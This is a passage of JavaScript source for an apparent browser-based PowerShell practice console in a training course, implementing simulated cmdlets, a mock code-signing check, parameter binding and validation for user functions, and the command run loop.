    if (this.cwd !== was || b.pos.length || b.has('Path')) this.locStack.push(was);
    return [];
  });
  def('Pop-Location', 'Goes back to the folder Push-Location remembered.', function () {
    this.locStack = this.locStack || [];
    if (this.locStack.length) this.cwd = this.locStack.pop();
    return [];
  });

  // ---- Windows features ----
  def('Get-WindowsFeature', 'Lists the Windows Server roles and features, and whether each is installed.', function (b) {
    var feats = [[0, 'Web Server (IIS)', 'Web-Server', 1], [1, 'Web Server', 'Web-WebServer', 1], [2, 'Common HTTP Features', 'Web-Common-Http', 1], [3, 'Default Document', 'Web-Default-Doc', 1],
      [3, 'Static Content', 'Web-Static-Content', 1], [2, 'Security', 'Web-Security', 1], [3, 'Request Filtering', 'Web-Filtering', 1], [3, 'Windows Authentication', 'Web-Windows-Auth', 0],
      [1, 'Management Tools', 'Web-Mgmt-Tools', 1], [2, 'IIS Management Console', 'Web-Mgmt-Console', 1], [0, 'Windows Server Backup', 'Windows-Server-Backup', 0],
      [0, 'Telnet Client', 'Telnet-Client', 0], [0, 'Windows PowerShell', 'PowerShellRoot', 1], [1, 'Windows PowerShell 5.1', 'PowerShell', 1], [1, 'Windows PowerShell ISE', 'PowerShell-ISE', 1],
      [0, 'Microsoft Defender Antivirus', 'Windows-Defender', 1]];
    var name = b.get('Name', 0);
    if (name !== undefined) { var r = toArr(name).map(wildToRe); feats = feats.filter(function (f) { return r.some(function (x) { return x.test(f[2]); }); }); }
    var lines = ['', 'Display Name                                            Name                       Install State', '------------                                            ----                       -------------'];
    feats.forEach(function (f) {
      var dn = new Array(f[0] * 4 + 1).join(' ') + '[' + (f[3] ? 'X' : ' ') + '] ' + f[1];
      lines.push(pad2(dn, 56) + pad2(f[2], 27) + (f[3] ? 'Installed' : 'Available'));
    });
    lines.push('');
    return { __formatted: true, lines: lines };
  });

  def('Get-WmiObject', 'The older way to read WMI information (Windows PowerShell 5.1 only). Get-CimInstance is the newer way.', function (b) {
    return COMMANDS['get-ciminstance'].impl.call(this, b);
  });

  // ---- variables ----
  def('New-Variable', 'Makes a new variable.', function (b) {
    var n = toStr(b.get('Name', 0)).replace(/^\$/, '').toLowerCase();
    if (this.vars[n] !== undefined) throw new PSError('New-Variable : A variable with name \'' + n + '\' already exists.');
    this.vars[n] = b.get('Value', 1); return [];
  });
  def('Set-Variable', 'Sets a variable. Most people just write $name = value.', function (b) {
    this.vars[toStr(b.get('Name', 0)).replace(/^\$/, '').toLowerCase()] = b.get('Value', 1); return [];
  });
  def('Clear-Variable', 'Empties a variable but keeps it.', function (b) {
    var self = this;
    toArr(b.get('Name', 0)).forEach(function (x) { var n = toStr(x).replace(/^\$/, '').toLowerCase(); if (self.vars[n] === undefined) self.nonTerm("Clear-Variable : Cannot find a variable with the name '" + n + "'."); else self.vars[n] = null; });
    return [];
  });
  def('Remove-Variable', 'Deletes a variable.', function (b) {
    var self = this;
    toArr(b.get('Name', 0)).forEach(function (x) { var n = toStr(x).replace(/^\$/, '').toLowerCase(); if (self.vars[n] === undefined) self.nonTerm("Remove-Variable : Cannot find a variable with the name '" + n + "'."); else delete self.vars[n]; });
    return [];
  });

  // ---- formatting ----
  def('Format-Wide', 'Shows one property of each object, in columns across the screen.', function (b, input) {
    if (input === null && b.has('InputObject')) input = toArr(b.get('InputObject'));
    needInput(input, 'Format-Wide');
    var items = flat(input), prop = b.get('Property', 0), cols = b.has('Column') ? Number(b.get('Column')) : 2;
    var vals = items.map(function (o) {
      if (!isObj(o)) return toStr(o);
      if (prop !== undefined) return cellStr(getProp(o, toStr(prop)));
      if (o.Name !== undefined) return toStr(o.Name);
      var k = propsFor(o); return cellStr(getProp(o, typeof k[0] === 'object' ? k[0].label : k[0]));
    });
    var w = Math.floor(96 / cols), lines = [''];
    for (var i = 0; i < vals.length; i += cols) lines.push(vals.slice(i, i + cols).map(function (v, j) { return j === cols - 1 ? v : pad2(v.length >= w ? v.substr(0, w - 4) + '...' : v, w); }).join('').replace(/\s+$/, ''));
    lines.push('');
    return { __formatted: true, lines: lines };
  });
  def('Get-Unique', 'Drops repeated items from a sorted list.', function (b, input) {
    if (input === null && b.has('InputObject')) input = toArr(b.get('InputObject'));
    needInput(input, 'Get-Unique');
    var out = [];
    flat(input).forEach(function (x) { if (!out.length || !eqVals(out[out.length - 1], x)) out.push(x); });
    return out;
  });

  // ---- older programs ----
  def('systeminfo', 'Shows a summary of the computer (an older program; its output is text).', function () {
    var boot = COMMANDS['get-ciminstance'].impl.call(this, { get: function (n, i) { return i === 0 || n === 'ClassName' ? 'Win32_OperatingSystem' : undefined; } }).LastBootUpTime;
    return ['', 'Host Name:                 ' + COMPUTER, 'OS Name:                   Microsoft Windows Server 2022 Standard', 'OS Version:                10.0.20348 N/A Build 20348',
      'OS Manufacturer:           Microsoft Corporation', 'OS Configuration:          Member Server', 'Registered Owner:          Lab Admin', 'Original Install Date:     ' + fmtDate(daysAgo(200, 9), 'M/d/yyyy, h:mm:ss tt'),
      'System Boot Time:          ' + fmtDate(boot, 'M/d/yyyy, h:mm:ss tt'), 'System Manufacturer:       Microsoft Corporation', 'System Model:              Virtual Machine', 'System Type:               x64-based PC',
      'Total Physical Memory:     8,191 MB', 'Available Physical Memory: 3,820 MB', 'Domain:                    lab.local', 'Logon Server:              \\\\LAB-DC01',
      'Hotfix(s):                 4 Hotfix(s) Installed.', '                           [01]: KB5011497', '                           [02]: KB5031364', '                           [03]: KB5032198', '                           [04]: KB5034439'];
  }, { app: true });
  def('exit', 'Closes the PowerShell window (in a script, ends the script).', function (b) {
    if (this.depth > 0 || this._inTask) { var xs = new ExitSignal(); xs.code = b.pos.length ? Number(this.evalExpr(b.pos[0])) || 0 : 0; throw xs; }
    throw new PSError('exit would close this PowerShell window (or end a script). The practice console stays open.', 'unsupported');
  });
  def('Read-Host', 'Waits for someone to type an answer, and returns it.', function (b) {
    throw new PSError('Read-Host waits for you to type an answer' + (b.has('Prompt') || b.pos.length ? ' to "' + toStr(b.get('Prompt', 0)) + '"' : '') + '. The practice console can\'t pause for input, so set the value directly instead, like $name = \'LAB-WEB01\'. On your lab VM, Read-Host works normally.', 'unsupported');
  });



  // ---- code signing (Expert Day 5) ----
  function sigHash(text) {
    var h = 5381; for (var i = 0; i < text.length; i++) { h = ((h << 5) + h + text.charCodeAt(i)) >>> 0; }
    return ('00000000' + h.toString(16).toUpperCase()).slice(-8);
  }
  var SIG_START = '# SIG # Begin signature block', SIG_END = '# SIG # End signature block';
  function splitSig(content) {
    var i = content.indexOf(SIG_START);
    if (i < 0) return { body: content, sig: null };
    var j = content.indexOf(SIG_END, i), block = content.substring(i, j < 0 ? content.length : j), m = /# MIIx([0-9A-F]{8})\|([0-9A-F]{40})/.exec(block);
    var after = j < 0 ? '' : content.substring(j + SIG_END.length).replace(/^\r?\n/, '');
    return { body: (content.substring(0, i) + after).replace(/\s*$/, '\n'), sig: m ? { hash: m[1], thumb: m[2] } : { hash: '', thumb: '' } };
  }
  Session.prototype.sigStatus = function (nd) {
    var self = this, parts = splitSig(nd.content || '');
    var base = { __type: 'Signature', SignerCertificate: null, TimeStamperCertificate: null, Path: nd.path };
    if (!parts.sig) { base.Status = 'NotSigned'; base.StatusMessage = 'The file ' + nd.path + ' is not digitally signed.'; return base; }
    var cert = (this.userCerts || []).filter(function (c) { return c.Thumbprint === parts.sig.thumb; })[0] || null;
    base.SignerCertificate = cert;
    if (sigHash(parts.body.replace(/\s*$/, '\n')) !== parts.sig.hash) { base.Status = 'HashMismatch'; base.StatusMessage = 'The contents of file ' + nd.path + ' might have been changed by an unauthorized user or process, because the hash of the file does not match the hash stored in the digital signature.'; return base; }
    base.Status = 'Valid'; base.StatusMessage = 'Signature verified.'; base.TimeStamperCertificate = self.__ts ? cert : null;
    return base;
  };
  DEFAULT_PROPS.Signature = ['SignerCertificate', 'Status', 'StatusMessage', 'Path'];
  def('Get-AuthenticodeSignature', 'Shows whether a script is signed, and whether it has changed since it was signed.', function (b) {
    var self = this, out = [];
    toArr(b.get('FilePath', 0) || b.get('LiteralPath')).forEach(function (p) {
      var ns = self.globNodes(p);
      if (!ns.length) { self.nonTerm("Get-AuthenticodeSignature : Cannot find path '" + self.resolvePath(p) + "' because it does not exist."); return; }
      ns.forEach(function (nd) { if (nd.type === 'file') { var st = self.sigStatus(nd); st.SignerCertificate = st.SignerCertificate ? st.SignerCertificate.Thumbprint : ''; out.push(st); } });
    });
    return out;
  });
  def('Set-AuthenticodeSignature', 'Signs a script with a code signing certificate.', function (b) {
    var self = this, cert = b.get('Certificate', 1), out = [];
    if (isArr(cert)) cert = cert[0];
    if (!cert || cert.__type !== 'Cert') throw new PSError("Set-AuthenticodeSignature : Cannot bind argument to parameter 'Certificate' because it is null. Get one first: $cert = Get-ChildItem Cert:\\CurrentUser\\My -CodeSigningCert");
    if (!cert.__codeSigning) throw new PSError('Set-AuthenticodeSignature : Cannot sign code. The specified certificate is not suitable for code signing.');
    var ts = b.has('TimestampServer');
    toArr(b.get('FilePath', 0)).forEach(function (p) {
      var ns = self.globNodes(p);
      if (!ns.length) { self.nonTerm("Set-AuthenticodeSignature : Cannot find path '" + self.resolvePath(p) + "' because it does not exist."); return; }
      ns.forEach(function (nd) {
        if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Set-AuthenticodeSignature" on target "' + nd.path + '".'); return; }
        var body = splitSig(nd.content || '').body.replace(/\s*$/, '\n');
        nd.content = body + SIG_START + '\n# MIIx' + sigHash(body) + '|' + cert.Thumbprint + '\n# ' + (ts ? 'timestamped ' : '') + 'signature data (made up for the practice console)\n' + SIG_END + '\n';
        nd.mtime = new Date();
        var st = self.sigStatus(nd); st.SignerCertificate = cert.Thumbprint; out.push(st);
      });
    });
    return out;
  });

  // ======================================================================
  //  Functions you write yourself (Month 2 onward)
  // ======================================================================
  var COMMON_PARAMS = { verbose: 'Verbose', debug: 'Debug', whatif: 'WhatIf', confirm: 'Confirm', erroraction: 'ErrorAction', ea: 'ErrorAction',
    errorvariable: 'ErrorVariable', ev: 'ErrorVariable', warningaction: 'WarningAction', wa: 'WarningAction', outvariable: 'OutVariable', ov: 'OutVariable',
    informationaction: 'InformationAction', ia: 'InformationAction', pipelinevariable: 'PipelineVariable' };
  function attrOf(p, name) { for (var i = 0; i < (p.attrs || []).length; i++) if (p.attrs[i].name === name) return p.attrs[i]; return null; }
  function attrsOf(p, name) { return (p.attrs || []).filter(function (a) { return a.name === name; }); }
  function isAdvanced(fn) { return fn.attrs.some(function (a) { return a.name === 'cmdletbinding'; }) || fn.params.some(function (p) { return !!attrOf(p, 'parameter'); }); }

  Session.prototype.attrVal = function (at, key, posIndex) {
    if (!at) return undefined;
    if (at.named[key] !== undefined) return this.evalExpr(at.named[key]);
    if (posIndex !== undefined && at.pos[posIndex] !== undefined) return this.evalExpr(at.pos[posIndex]);
    return undefined;
  };
  Session.prototype.paramFlag = function (p, key, set) {
    // true if any [Parameter()] on p sets key (for the parameter set in use, when given)
    var self = this;
    return attrsOf(p, 'parameter').some(function (a) {
      if (set) { var ps = self.attrVal(a, 'parametersetname'); if (ps !== undefined && toStr(ps).toLowerCase() !== set.toLowerCase()) return false; }
      return truthy(self.attrVal(a, key));
    });
  };
  Session.prototype.paramSets = function (p) {
    var self = this, sets = [];
    attrsOf(p, 'parameter').forEach(function (a) { var ps = self.attrVal(a, 'parametersetname'); sets.push(ps === undefined ? '__AllParameterSets' : toStr(ps)); });
    return sets.length ? sets : ['__AllParameterSets'];
  };
  Session.prototype.findFnParam = function (fn, given) {
    var g = given.toLowerCase(), self = this, exact = null, pref = [];
    fn.params.forEach(function (p) {
      var names = [p.name.toLowerCase()];
      attrsOf(p, 'alias').forEach(function (a) { a.pos.forEach(function (x) { toArr(self.evalExpr(x)).forEach(function (n) { names.push(toStr(n).toLowerCase()); }); }); });
      if (names.indexOf(g) >= 0) exact = p;
      else if (names.some(function (n) { return n.indexOf(g) === 0; })) pref.push(p);
    });
    if (exact) return exact;
    if (pref.length === 1) return pref[0];
    if (pref.length > 1) throw new PSError(fn.name + " : Parameter cannot be processed because the parameter name '" + given + "' is ambiguous. Possible matches include: " + pref.map(function (p) { return '-' + p.name; }).join(' ') + '.');
    return null;
  };
  Session.prototype.checkParamValue = function (fn, p, val) {
    var self = this, items = isArr(val) ? val : [val], label = "Cannot validate argument on parameter '" + p.name + "'. ";
    var pre = fn.name + ' : ';
    if (attrOf(p, 'validatenotnullorempty') && (val === null || val === '' || (isArr(val) && !val.length)))
      throw new PSError(pre + label + 'The argument is null or empty. Provide an argument that is not null or empty, and then try the command again.');
    if (attrOf(p, 'validatenotnull') && val === null)
      throw new PSError(pre + label + 'The argument is null. Provide a valid value for the argument, and then try the command again.');
    var vs = attrOf(p, 'validateset');
    if (vs) {
      var allowed = []; vs.pos.forEach(function (x) { toArr(self.evalExpr(x)).forEach(function (a) { allowed.push(toStr(a)); }); });
      items.forEach(function (it) {
        if (!allowed.some(function (a) { return a.toLowerCase() === toStr(it).toLowerCase(); }))
          throw new PSError(pre + label + 'The argument "' + toStr(it) + '" does not belong to the set "' + allowed.join(',') + '" specified by the ValidateSet attribute. Supply an argument that is in the set and then try the command again.');
      });
    }
    var vr = attrOf(p, 'validaterange');
    if (vr) {
      var lo = this.evalExpr(vr.pos[0]), hi = this.evalExpr(vr.pos[1]);
      items.forEach(function (it) {
        if (Number(it) < Number(lo)) throw new PSError(pre + label + 'The ' + toStr(it) + ' argument is less than the minimum allowed range of ' + toStr(lo) + '. Supply an argument that is greater than or equal to ' + toStr(lo) + ' and then try the command again.');
        if (Number(it) > Number(hi)) throw new PSError(pre + label + 'The ' + toStr(it) + ' argument is greater than the maximum allowed range of ' + toStr(hi) + '. Supply an argument that is less than or equal to ' + toStr(hi) + ' and then try the command again.');
      });
    }
    var vc = attrOf(p, 'validatecount');
    if (vc) {
      var cmin = Number(this.evalExpr(vc.pos[0])), cmax = Number(this.evalExpr(vc.pos[1]));
      if (items.length < cmin || items.length > cmax) throw new PSError(pre + label + 'The parameter requires at least ' + cmin + ' value(s) and no more than ' + cmax + ' value(s) - ' + items.length + ' value(s) were provided.');
    }
    var vl = attrOf(p, 'validatelength');
    if (vl) {
      var lmin = Number(this.evalExpr(vl.pos[0])), lmax = Number(this.evalExpr(vl.pos[1]));
      items.forEach(function (it) {
        var L = toStr(it).length;
        if (L < lmin) throw new PSError(pre + label + 'The character length of the ' + L + ' argument is too short. Specify an argument with a length that is greater than or equal to "' + lmin + '", and then try the command again.');
        if (L > lmax) throw new PSError(pre + label + 'The character length of the ' + L + ' argument is too long. Shorten the character length of the argument so it is fewer than or equal to "' + lmax + '" characters, and then try the command again.');
      });
    }
    var vp = attrOf(p, 'validatepattern');
    if (vp) {
      var pat = toStr(this.evalExpr(vp.pos[0])), re;
      try { re = new RegExp(pat, 'i'); } catch (rx) { throw new PSError('The ValidatePattern pattern "' + pat + '" is not a valid regular expression.'); }
      items.forEach(function (it) {
        if (!re.test(toStr(it))) throw new PSError(pre + label + 'The argument "' + toStr(it) + '" does not match the "' + pat + '" pattern. Supply an argument that matches "' + pat + '" and try the command again.');
      });
    }
    var vsc = attrOf(p, 'validatescript');
    if (vsc) {
      var sb = this.evalExpr(vsc.pos[0]); sb.__text = ' ' + (vsc.pos[0].text || '...') + ' ';
      items.forEach(function (it) {
        var ok = false;
        try { ok = truthy(unwrap(self.runBlockWith(sb, it))); }
        catch (vx) { if (!(vx instanceof PSError)) throw vx; if (vx.thrown) throw new PSError(pre + label + vx.message); ok = false; }
        if (!ok) throw new PSError(pre + label + 'The "' + (sb.__text || ' ... ') + '" validation script for the argument with value "' + toStr(it) + '" did not return a result of True. Determine why the validation script failed, and then try the command again.');
      });
    }
  };
  Session.prototype.castParam = function (fn, p, val) {
    if (!p.type || /^switch$/i.test(p.type) || val === null) return val;
    try {
      if (/\[\]$/.test(p.type)) { var et = p.type.replace(/\[\]$/, ''), self = this; return toArr(val).map(function (x) { return self.cast(et, x); }); }
      return this.cast(p.type, val);
    } catch (cx) {
      if (!(cx instanceof PSError)) throw cx;
      var tn = { int: 'System.Int32', string: 'System.String', datetime: 'System.DateTime', bool: 'System.Boolean', double: 'System.Double' }[p.type.toLowerCase()] || p.type;
      throw new PSError(fn.name + " : Cannot process argument transformation on parameter '" + p.name + "'. Cannot convert value \"" + toStr(val) + '" to type "' + tn + '". Error: "Input string was not in a correct format."');
    }
  };


  Session.prototype.functionHelp = function (fn) {
    var self = this, sets = {};
    fn.params.forEach(function (p) { self.paramSets(p).forEach(function (s0) { sets[s0] = true; }); });
    var names = Object.keys(sets).filter(function (x) { return x !== '__AllParameterSets'; });
    if (!names.length) names = ['__AllParameterSets'];
    var adv = isAdvanced(fn);
    function syntax(set) {
      var parts = [fn.name];
      fn.params.forEach(function (p) {
        var ss = self.paramSets(p);
        if (ss.indexOf('__AllParameterSets') < 0 && ss.indexOf(set) < 0 && set !== '__AllParameterSets') return;
        var t = p.type ? (/^switch$/i.test(p.type) ? '' : ' <' + p.type + '>') : ' <Object>';
        var piece = '-' + p.name + t;
        parts.push(self.paramFlag(p, 'mandatory', set === '__AllParameterSets' ? null : set) ? piece : '[' + piece + ']');
      });
      if (adv) parts.push('[<CommonParameters>]');
      return '    ' + parts.join(' ');
    }
    var lines = ['', 'NAME', '    ' + fn.name, '', 'SYNTAX'];
    names.forEach(function (st) { lines.push(syntax(st)); lines.push(''); });
    lines.push('ALIASES', '    None', '', 'REMARKS', '    ' + fn.name + ' is a function defined in this session. Add comment-based help', '    (a <# .SYNOPSIS ... #> block inside the function) to give it a description and examples.');
    return lines.join('\n');
  };
  Session.prototype.invokeFunction = function (fn, el, input) {
    var self = this, adv = isAdvanced(fn);
    if ((this.fnStack || []).length > 40) throw new PSError('The function ' + fn.name + ' called itself too many times, so the practice console stopped it.');
    // ---- sort out the arguments ----
    var bound = {}, common = {}, extra = [], posNodes = [];
    // The parser guesses switches by name (like -File), so -File $f can arrive as a switch plus a loose value.
    // For a parameter that isn't a [switch], join them back up.
    var fixedArgs = [];
    for (var ai = 0; ai < el.args.length; ai++) {
      var a0 = el.args[ai], nx = el.args[ai + 1];
      if (a0.name && a0.value && a0.value.t === 'bool' && a0.value.v === true && nx && nx.name === null) {
        var pp0 = self.findFnParam(fn, a0.name);
        if (pp0 && !(pp0.type && /^switch$/i.test(pp0.type))) { fixedArgs.push({ name: a0.name, value: nx.value }); ai++; continue; }
      }
      fixedArgs.push(a0);
    }
    el = { name: el.name, args: fixedArgs, dot: el.dot };
    el.args.forEach(function (a) {
      if (a.name === null) { posNodes.push(a.value); return; }
      var p = self.findFnParam(fn, a.name);
      if (p) { bound[p.name.toLowerCase()] = { p: p, val: self.evalExpr(a.value), sw: a.value && a.value.t === 'bool' }; return; }
      var cn = COMMON_PARAMS[a.name.toLowerCase()];
      if (!cn) { for (var k in COMMON_PARAMS) if (k.length > 2 && k.indexOf(a.name.toLowerCase()) === 0) { cn = COMMON_PARAMS[k]; break; } }
      if (cn && adv) { common[cn] = self.evalExpr(a.value); return; }
      if (adv) throw new PSError(fn.name + " : A parameter cannot be found that matches parameter name '" + a.name + "'.");
      extra.push('-' + a.name); if (!(a.value && a.value.t === 'bool')) extra.push(self.evalExpr(a.value));
    });
    // switch given with a value that the parser took as a switch: fine. Positional:
    var positional = fn.params.filter(function (p) { return !(p.type && /^switch$/i.test(p.type)); });
    // explicit Position= ordering if given
    var withPos = positional.filter(function (p) { return attrsOf(p, 'parameter').some(function (a) { return a.named.position !== undefined; }); });
    if (withPos.length) positional = withPos.sort(function (x, y) { return Number(self.attrVal(attrOf(x, 'parameter'), 'position')) - Number(self.attrVal(attrOf(y, 'parameter'), 'position')); });
    else if (adv && fn.attrs.some(function (a) { return a.name === 'cmdletbinding' && a.named.positionalbinding && !truthy(self.evalExpr(a.named.positionalbinding)); })) positional = [];
    posNodes.forEach(function (nd) {
      var target = positional.filter(function (p) { return !bound[p.name.toLowerCase()]; })[0];
      var v = self.evalExpr(nd);
      if (target) bound[target.name.toLowerCase()] = { p: target, val: v };
      else if (adv) throw new PSError(fn.name + " : A positional parameter cannot be found that accepts argument '" + toStr(v) + "'.");
      else extra.push(v);
    });

    // ---- parameter set ----
    var cb = fn.attrs.filter(function (a) { return a.name === 'cmdletbinding'; })[0];
    var defaultSet = cb ? this.attrVal(cb, 'defaultparametersetname') : undefined;
    var allSets = {};
    fn.params.forEach(function (p) { self.paramSets(p).forEach(function (s0) { if (s0 !== '__AllParameterSets') allSets[s0] = true; }); });
    var setNames = Object.keys(allSets), setName = '__AllParameterSets';
    var pipeItemsPeek = input === null ? null : flat(input);
    if (setNames.length) {
      var cands = setNames.filter(function (sn) {
        return Object.keys(bound).every(function (k) { var ss = self.paramSets(bound[k].p); return ss.indexOf('__AllParameterSets') >= 0 || ss.map(function (x) { return x.toLowerCase(); }).indexOf(sn.toLowerCase()) >= 0; });
      });
      if (cands.length > 1 && pipeItemsPeek && pipeItemsPeek.length) {
        var byPipe = cands.filter(function (sn) { return fn.params.some(function (p) { return self.paramFlag(p, 'valuefrompipeline', sn) && !bound[p.name.toLowerCase()]; }); });
        if (byPipe.length) cands = byPipe;
      }
      if (cands.length > 1) {
        var specific = cands.filter(function (sn) { return Object.keys(bound).some(function (k) { return self.paramSets(bound[k].p).map(function (x) { return x.toLowerCase(); }).indexOf(sn.toLowerCase()) >= 0; }); });
        if (specific.length) cands = specific;
      }
      if (cands.length === 1) setName = cands[0];
      else if (cands.length > 1 && defaultSet !== undefined && cands.map(function (x) { return x.toLowerCase(); }).indexOf(toStr(defaultSet).toLowerCase()) >= 0) setName = toStr(defaultSet);
      else if (cands.length > 1) setName = cands[0];
      else throw new PSError(fn.name + ' : Parameter set cannot be resolved using the specified named parameters. One or more parameters issued cannot be used together or an insufficient number of parameters were provided.');
    }
    function inSet(p) { var ss = self.paramSets(p); return ss.indexOf('__AllParameterSets') >= 0 || ss.map(function (x) { return x.toLowerCase(); }).indexOf(setName.toLowerCase()) >= 0; }

    // ---- validate and cast what was given ----
    Object.keys(bound).forEach(function (k) {
      var b = bound[k], p = b.p;
      if (p.type && /^switch$/i.test(p.type)) { b.val = truthy(b.val); return; }
      b.val = self.castParam(fn, p, b.val);
      self.checkParamValue(fn, p, b.val);
    });

    // ---- new scope ----
    var parentVars = this.vars;
    if (!this.rootVars || !(this.fnStack && this.fnStack.length)) this.rootVars = this.vars;
    var scope = Object.create(parentVars);
    scope['_'] = null;
    this.vars = scope;
    this.fnStack = this.fnStack || [];
    this.fnStack.push(fn.name);
    if (common.Verbose !== undefined) scope['verbosepreference'] = truthy(common.Verbose) ? 'Continue' : 'SilentlyContinue';
    if (common.Debug !== undefined && truthy(common.Debug)) scope['debugpreference'] = 'Continue';
    if (common.WhatIf !== undefined) scope['whatifpreference'] = truthy(common.WhatIf);
    scope['__confirmimpact'] = cb ? toStr(this.attrVal(cb, 'confirmimpact') || 'Medium') : 'Medium';
    if (common.Confirm !== undefined) scope['confirmpreference'] = truthy(common.Confirm) ? 'Low' : 'None';
    if (common.ErrorAction !== undefined) scope['erroractionpreference'] = toStr(common.ErrorAction);
    if (common.ErrorVariable !== undefined) { this.rootVars[toStr(common.ErrorVariable).replace(/^\+/, '').toLowerCase()] = []; }
    var psb = newHash();
    var supportsSP = cb && truthy(this.attrVal(cb, 'supportsshouldprocess'));
    scope['pscmdlet'] = adv ? { __type: 'PSCmdlet', ParameterSetName: setName, MyInvocation: fn.name } : null;
    scope['myinvocation'] = { __type: 'InvocationInfo', MyCommand: { __type: 'PSCustomObject', Name: fn.name, CommandType: 'Function' }, InvocationName: el.name, Line: this.currentLine || '' };
    scope['args'] = extra;
    void supportsSP;
    var errBefore = this.errCount || 0;

    function setParam(p, val) { scope[p.name.toLowerCase()] = val; }
    function bindDefaults() {
      fn.params.forEach(function (p) {
        var k = p.name.toLowerCase();
        if (bound[k]) { setParam(p, bound[k].val); var bk = p.name; psb.__data[k] = bound[k].val; psb.__keys[k] = bk; return; }
        var dv = p.dflt ? self.evalExpr(p.dflt) : (p.type && /^switch$/i.test(p.type) ? false : null);
        if (dv !== null && p.type && !/^switch$/i.test(p.type)) dv = self.castParam(fn, p, dv);
        setParam(p, dv);
      });
      scope['psboundparameters'] = psb;
    }
    function checkMandatory(pipeBound) {
      var missing = fn.params.filter(function (p) {
        var k = p.name.toLowerCase();
        return inSet(p) && self.paramFlag(p, 'mandatory', setName === '__AllParameterSets' ? null : setName) && !bound[k] && !(pipeBound && pipeBound[k]);
      }).map(function (p) { return p.name; });
      if (missing.length) throw new PSError(fn.name + ' : Cannot process command because of one or more missing mandatory parameters: ' + missing.join(' ') + '.' +
        '\n(In a real PowerShell window, it would prompt you to type ' + (missing.length > 1 ? 'them' : 'it') + '. Here, add -' + missing[0] + ' and a value.)');
    }
    function runPart(stmts, item, hasItem) {
      if (!stmts) return [];
      var saved = scope['_'];
      if (hasItem) scope['_'] = item;
      try { return self.execBody(stmts); }
      catch (rex) { if (rex instanceof ReturnSignal) return (rex.partial || []).concat(rex.value || []); throw rex; }
      finally { if (hasItem) scope['_'] = saved; }
    }

    var out = [];
    try {
      bindDefaults();
      var items = input === null ? null : flat(input);
      var pipeParams = fn.params.filter(function (p) { return inSet(p) && !bound[p.name.toLowerCase()] && self.paramFlag(p, 'valuefrompipeline', setName === '__AllParameterSets' ? null : setName); });
      var propParams = fn.params.filter(function (p) { return inSet(p) && !bound[p.name.toLowerCase()] && self.paramFlag(p, 'valuefrompipelinebypropertyname', setName === '__AllParameterSets' ? null : setName); });
      if (items && items.length && !pipeParams.length && !propParams.length && adv && !fn.blocks)
        ; // advanced function without pipeline parameters: input is ignored, like PowerShell (with an error); keep it simple
      var blocks = fn.blocks || { end: fn.body };
      if (fn.filter) blocks = { process: fn.body };
      if (!items || !items.length) {
        checkMandatory(null);
        scope['input'] = [];
        out = out.concat(runPart(blocks.begin)).concat(runPart(blocks.process, null, false)).concat(runPart(blocks.end));
      } else {
        out = out.concat(runPart(blocks.begin));
        scope['input'] = items;
        if (blocks.process) {
          items.forEach(function (it) {
            var pb = {};
            pipeParams.forEach(function (p) { var v = self.castParam(fn, p, it); self.checkParamValue(fn, p, v); setParam(p, v); pb[p.name.toLowerCase()] = true; });
            propParams.forEach(function (p) {
              if (pb[p.name.toLowerCase()]) return;
              var names = [p.name]; attrsOf(p, 'alias').forEach(function (a) { a.pos.forEach(function (x) { toArr(self.evalExpr(x)).forEach(function (n) { names.push(toStr(n)); }); }); });
              for (var ni = 0; ni < names.length; ni++) {
                var pv = isObj(it) ? getProp(it, names[ni]) : undefined;
                if (pv !== undefined && pv !== null) { pv = self.castParam(fn, p, pv); self.checkParamValue(fn, p, pv); setParam(p, pv); pb[p.name.toLowerCase()] = true; break; }
              }
            });
            checkMandatory(pb);
            out = out.concat(runPart(blocks.process, it, true));
          });
        } else {
          var last = items[items.length - 1];
          pipeParams.forEach(function (p) { setParam(p, self.castParam(fn, p, last)); });
          checkMandatory(pipeParams.reduce(function (acc, p) { acc[p.name.toLowerCase()] = true; return acc; }, {}));
        }
        out = out.concat(runPart(blocks.end));
      }
    } catch (fx) {
      if (fx instanceof PSError) fx.partial = out.concat(fx.partial || []);
      throw fx;
    } finally {
      this.vars = parentVars;
      this.fnStack.pop();
      if (common.ErrorVariable !== undefined) {
        var evn = toStr(common.ErrorVariable).replace(/^\+/, '').toLowerCase(), newErrs = this.vars['error'].slice(0, (this.errCount || 0) - errBefore);
        (this.rootVars || this.vars)[evn] = newErrs;
      }
    }
    return out;
  };

  // ======================================================================
  //  Public API
  // ======================================================================
  Session.prototype.run = function (code) {
    this.out = [];
    var trimmed = String(code).replace(/\s+$/, '');
    if (trimmed) this._pendingHistory = trimmed;
    var stmts;
    try { stmts = new Parser(tokenize(code)).parseProgram(); }
    catch (e) { if (e instanceof PSError) { this.emitText(e.message, e.kind === 'unsupported' ? 'note' : 'err'); return this.out; } throw e; }
    this.currentLine = trimmed.split('\n')[0];
    // A script pasted whole, starting with [CmdletBinding()] or param(): run it the way a .ps1 runs,
    // so $PSCmdlet, -WhatIf support and parameter defaults all work.
    var lead = 0, sattrs = [];
    while (lead < stmts.length && stmts[lead].t === 'cmdletbinding') { sattrs = sattrs.concat(stmts[lead].attrs); lead++; }
    if (lead < stmts.length && stmts[lead].t === 'param' && (sattrs.length || stmts[lead].params.some(function (p) { return p.attrs && p.attrs.length; }))) {
      var sfn = { t: 'funcdef', name: 'Script', attrs: sattrs, params: stmts[lead].params, body: stmts.slice(lead + 1), blocks: null, script: true };
      stmts = [{ t: '__script', fn: sfn }];
    }
    for (var i = 0; i < stmts.length; i++) {
      try {
        var before0 = this.errCount || 0;
        var vals = this.execStmtCollect(stmts[i]);
        if (stmts[i].t === 'pipe' && stmts[i].elems.length) this.lastOk = (this.errCount || 0) === before0;
        var self = this;
        formatValues(this, vals).forEach(function (l) { self.out.push(l); });
      } catch (e2) {
        if (e2 instanceof ExitSignal) { var mx = this; this.lastExit = e2.code; formatValues(this, e2.partial || []).forEach(function (l) { mx.out.push(l); }); break; }
        if (e2 instanceof ReturnSignal) { var me = this; formatValues(this, (e2.partial || []).concat(e2.value || [])).forEach(function (l) { me.out.push(l); }); break; }
        if (e2 instanceof BreakSignal || e2 instanceof ContinueSignal) break;
        if (e2 instanceof PSError) {
          var me2 = this;
          if (e2.partial && e2.partial.length) formatValues(this, e2.partial).forEach(function (l) { me2.out.push(l); });
          if (e2.kind !== 'unsupported' && !e2.recorded) this.vars['error'].unshift(this.makeErrorRecord(e2.message, { thrown: e2.thrown }));
          this.lastOk = false;
          this.emitText(e2.message, e2.kind === 'unsupported' ? 'note' : 'err');
          if (e2.kind === 'unsupported') break; continue;
        }
